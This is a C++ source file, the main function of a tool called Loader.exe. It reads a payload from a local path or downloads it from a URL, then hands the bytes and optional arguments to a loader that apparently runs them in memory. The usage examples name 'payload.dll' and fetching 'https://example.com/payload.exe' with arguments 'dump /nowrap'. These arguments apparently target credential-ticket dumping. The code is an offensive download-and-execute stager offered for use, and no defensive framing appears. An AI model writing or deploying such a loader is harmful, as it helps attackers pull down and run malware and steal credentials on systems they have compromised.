#include "loader.h"

bool isURL(const std::string& input) {
    return input.find("http://") == 0 || input.find("https://") == 0;
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        std::cout << "Usage:" << std::endl
            << "  Loader.exe <path_or_url> [-args \"arg1 arg2 ...\"]" << std::endl
            << std::endl
            << "Examples:" << std::endl
            << "  Loader.exe C:\\payload.dll" << std::endl
            << "  Loader.exe https://example.com/payload.exe -args \"dump /nowrap\"" << std::endl;
        return 1;
    }

    std::string target = argv[1];
    std::vector<std::string> programArgs;

    // Parse -args
    for (int i = 2; i < argc; i++) {
        if (std::string(argv[i]) == "-args") {
            for (int j = i + 1; j < argc; j++) {
                programArgs.push_back(argv[j]);
            }
            break;
        }
    }

    if (!programArgs.empty()) {
        std::cout << "[*] Arguments: ";
        for (const auto& arg : programArgs)
            std::cout << arg << " ";
        std::cout << std::endl;
    }

    Loader loader;

    std::vector<BYTE> bytes;
    bool loaded = false;

    if (isURL(target)) {
        std::cout << "[*] Target is a URL: " << target << std::endl;
        loaded = loader.readFromHTTP(toWideString(target), bytes);
    }
    else {
        std::cout << "[*] Target is a file: " << target << std::endl;
        loaded = loader.readFromFile(target, bytes);
    }

    if (!loaded || bytes.empty()) {
        std::cout << "[!] Failed to read target" << std::endl;
        return 1;
    }

    loader.load(bytes, programArgs);
    return 0;
}